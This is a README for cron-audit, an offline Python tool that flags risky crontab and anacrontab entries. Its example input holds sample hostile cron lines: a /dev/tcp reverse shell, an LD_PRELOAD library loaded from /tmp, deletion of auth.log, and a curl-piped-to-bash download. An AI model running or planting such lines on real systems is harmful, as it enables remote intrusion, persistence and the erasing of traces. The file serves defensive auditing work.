# cron-audit

`cron-audit` is an offline Python CLI that audits crontab and anacrontab files. It finds download-and-execute chains, encoded payloads, reverse shells, log tampering, sensitive writes, and unsafe environment settings. Version **0.2.0**.

It reads local files only. It never edits configuration, runs external tools, or contacts the network.

## What it checks

- Parses user crontabs, system crontabs (`--system`), special schedules, environment assignments, comments, and malformed lines.
- Parses anacrontab files (`period delay job-id command`) with automatic detection.
- **high** – `download_and_execute`, `encoded_payload` (base64, xxd, eval, openssl enc -d, perl -e, hex printf), `sensitive_path_write`, `untrusted_env`, `temp_script_execution`, `reverse_shell`, and `log_tampering`.
- **medium** – `every_minute`, `ifs_obfuscation`, and `relative_path`.
- **low** – `reboot_entry` and `root_schedule`.
- Untrusted environment checks cover `BASH_ENV`, `ENV`, `LD_LIBRARY_PATH`, `LD_PRELOAD`, `PYTHONSTARTUP`, and PATH/PYTHONPATH pointing at temp directories.

Malformed or unreadable records are counted and reported, not raised as errors.

## Input formats

Cron/crontab files and anacrontab files (`--input-format {auto,cron,anacron}`). Auto-detection treats a first job line shaped like `digits digits non-schedule-field command...` as anacron.

## Install

Python 3.10 or newer is required. There are no runtime dependencies.

```bash
python -m pip install .
```

For development:

```bash
python -m pip install -e ".[dev]"
```

## Usage

```bash
cron-audit /etc/crontab /etc/cron.d/* --system
cron-audit /etc/anacrontab
cron-audit crontab.txt --min-severity high --format sarif
cron-audit /etc/cron.d/* --write-baseline cron-baseline.json
python -m cron_audit anacrontab
```

### Common CI gate options

| Option | Meaning |
| --- | --- |
| `--format {text,json,sarif}` | Output format (default: `text`). `--json` is kept as an alias for `--format json`. |
| `--min-severity {low,medium,high}` | Only report findings at or above this severity (default: `low`). |
| `--fail-on {any,high,medium,low}` | Exit with status 1 when a remaining finding meets the threshold (`--fail-on-findings` is an alias for `--fail-on any`). |
| `--ignore RULE[,RULE]` | Drop findings whose rule matches the comma-separated names or glob patterns. |
| `--baseline FILE` | Hide findings whose fingerprint exists in a baseline JSON file. |
| `--write-baseline FILE` | Write the current finding fingerprints to FILE and exit 0. |
| `--version` | Print the version. |

Exit codes: `0` for a completed scan with no failing condition, `1` when a `--fail-on` condition is met by findings that remain after ignore, baseline, and severity filtering, and `2` when no input file could be read or the baseline file is invalid. Unreadable files produce warnings on stderr and entries in `errors`. `--write-baseline` always exits `0` after a successful scan.

Baseline entries store a truncated SHA-256 fingerprint of each finding, computed from stable fields only (rule, message, source, and similar values) and ignoring volatile fields such as line numbers, counts, examples, and timestamps. To refresh an accepted-risk baseline:

```bash
cron-audit anacrontab --write-baseline baseline.json
cron-audit anacrontab --baseline baseline.json --fail-on any --format sarif > report.sarif
```

### Real output example

Input `anacrontab`:

```text
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin
LD_PRELOAD=/tmp/lib.so
*/5 * * * * bash -i >& /dev/tcp/203.0.113.5/4444 0>&1
0 3 * * * rm -f /var/log/auth.log
7 25 cron.weekly curl -fsSL https://example.test/x.sh | bash
```

Command:

```bash
cron-audit anacrontab
```

Output:

```text
Scanned 1 file(s): 2 entry(ies), 2 env variable(s), 1 malformed line(s).
Findings (3):
  [HIGH] log_tampering (1): command removes, truncates, or edits files under /var/log examples=line 4: 0 3 * * * rm -f /var/log/auth.log
  [HIGH] reverse_shell (1): command opens a reverse shell or raw TCP channel examples=line 3: */5 * * * * bash -i >& /dev/tcp/203.0.113.5/4444 0>&1
  [HIGH] untrusted_env (1): cron environment changes loader, shell startup or temp PATH examples=line 2: LD_PRELOAD=/tmp/lib.so
```

## Tests and CI

```bash
ruff format --check .
ruff check .
mypy src
pytest -q --cov=cron_audit --cov-branch --cov-fail-under=90
python -m build
```

The GitHub Actions workflow runs the same checks on Python 3.10, 3.11, and 3.12 and enforces 90% branch coverage. Tests cover parsers, analyzers, CLI behavior, gate and baseline logic, corrupt input, and seeded fuzz cases.

## Honest limits

- Commands are pattern-matched as text; shell variables and wrapper scripts are not expanded or resolved.
- Anacron auto-detection is heuristic; use `--input-format anacron` or `cron` to be explicit.
- Files referenced by commands are not inspected.
- Detection is heuristic and meant to speed up human review; it is not a compliance certification or a replacement for reading the configuration.
